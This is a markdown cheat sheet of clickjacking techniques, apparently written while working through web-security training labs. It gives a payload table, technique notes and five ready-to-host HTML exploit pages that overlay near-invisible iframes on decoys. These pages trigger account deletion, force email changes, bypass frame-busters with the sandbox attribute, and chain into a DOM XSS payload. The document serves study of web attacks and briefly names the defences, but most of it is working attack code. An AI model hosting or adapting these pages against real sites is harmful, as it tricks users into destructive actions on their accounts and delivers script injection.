# Clickjacking

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Basic clickjacking with CSRF token protection | iframe of `/my-account` over a decoy | Transparent iframe (`opacity:0.0001`, higher z-index) over a `Click me` decoy, aligned so the decoy sits on the Delete account button | Victim clicks the decoy but hits the hidden framed button; the real in-frame click carries the CSRF token. No frame-ancestors/XFO = frameable |
| Clickjacking with prefilled form input | iframe `src=/my-account?email=...` over a decoy | Set iframe src with `email` as a URL param to prefill the field; align the decoy over Update email | Hidden click submits the form; the URL param fills the field with no typing |
| Clickjacking with a frame buster script | iframe of `/my-account` + sandbox | Add `sandbox="allow-forms"` to the iframe (omit allow-scripts / allow-top-navigation) | Sandbox without script/nav permissions stops the page's frame-buster JS from redirecting, so it stays framed |
| Exploiting clickjacking to trigger DOM-based XSS | iframe of `/feedback` prefilled via URL params over a decoy | Set iframe src to `/feedback#feedbackResult` with `name=<img src=1 onerror=print()>` (+ subject/message/email) as params; align decoy over Submit feedback | Clickjacking makes the victim submit the feedback form; the `name` param flows into a DOM XSS sink, firing the payload |
| Multistep clickjacking | iframe of `/my-account` over two decoys | Two decoy divs (`Click me first`, `Click me next`) positioned over the Delete account button and then the confirmation button | Delete is a two-click flow; place one decoy per step so the victim's two clicks walk through both |

## Notes

- Overlay a near-invisible iframe (opacity ~0.0001) over a decoy; position the target control under it with top/left.
- Beats CSRF tokens because the click is real and in-frame. Defenses: X-Frame-Options / CSP frame-ancestors.
- Frame-buster JS -> neutralize with iframe `sandbox="allow-forms"` (no allow-scripts/allow-top-navigation).
- Prefill form fields via URL params so the victim needn't type.
- Chain clickjacking + another bug: prefill a form (via URL params) whose field reaches an XSS sink, then frame it so the hidden click delivers the payload. Decoy sits over the real submit button; opacity can be higher here since you need the click placed, not hidden content.
- Multistep action -> one decoy per step, each positioned over that step's button (the second appears after the first click).

## Exploit scripts (verbatim)

Host on the exploit server. Replace `TARGET` with the lab host. Tweak `top`/`left` so the decoy sits on the real button.

### Basic (CSRF token present)
```html
<style>
#target_website{position:relative;width:500px;height:700px;opacity:0.00001;z-index:2}
#decoy_website{position:absolute;top:560px;left:60px;z-index:1}
</style>
<div id="decoy_website">Click me</div>
<iframe id="target_website" src="https://TARGET/my-account"></iframe>
```

### Prefilled form input (from URL param)
```html
<style>
#target_website{position:relative;width:500px;height:700px;opacity:0.00001;z-index:2}
#decoy_website{position:absolute;top:500px;left:60px;z-index:1}
</style>
<div id="decoy_website">Click me</div>
<iframe id="target_website"></iframe>
<script>
  const formUrl = new URL("https://TARGET/my-account");
  formUrl.searchParams.set("email","jane@example.com");
  document.getElementById("target_website").src = formUrl.toString();
</script>
```

### Frame buster script (sandbox bypass)
```html
<style>
#target_website{position:relative;width:500px;height:685px;opacity:0.00001;z-index:2}
#decoy_website{position:absolute;top:490px;left:60px;z-index:1}
</style>
<div id="decoy_website">Click me</div>
<iframe id="target_website" sandbox="allow-forms"></iframe>
<script>
  const formUrl = new URL("https://TARGET/my-account");
  formUrl.searchParams.set("email","jane@example.com");
  document.getElementById("target_website").src = formUrl.toString();
</script>
```

### Trigger DOM-based XSS (feedback form)
```html
<style>
#target_website{position:relative;width:500px;height:685px;opacity:0.5;z-index:2}
#decoy_website{position:absolute;top:610px;left:50px;z-index:1}
</style>
<div id="decoy_website">Click me</div>
<iframe id="target_website"></iframe>
<script>
  const formUrl = new URL("https://TARGET/feedback#feedbackResult");
  formUrl.searchParams.set("name","<img src=1 onerror=print()>");
  formUrl.searchParams.set("subject","t");
  formUrl.searchParams.set("message","t");
  formUrl.searchParams.set("email","jane@example.com");
  document.getElementById("target_website").src = formUrl.toString();
</script>
```

### Multistep (two clicks)
```html
<style>
#target_website{position:relative;width:500px;height:685px;opacity:0.5;z-index:2}
#decoy_website{position:absolute;top:510px;left:50px;z-index:1}
#decoy_button{position:absolute;top:300px;left:230px;z-index:1}
</style>
<div id="decoy_website">Click me first</div>
<div id="decoy_button">Click me next</div>
<iframe id="target_website" src="https://TARGET/my-account"></iframe>
```
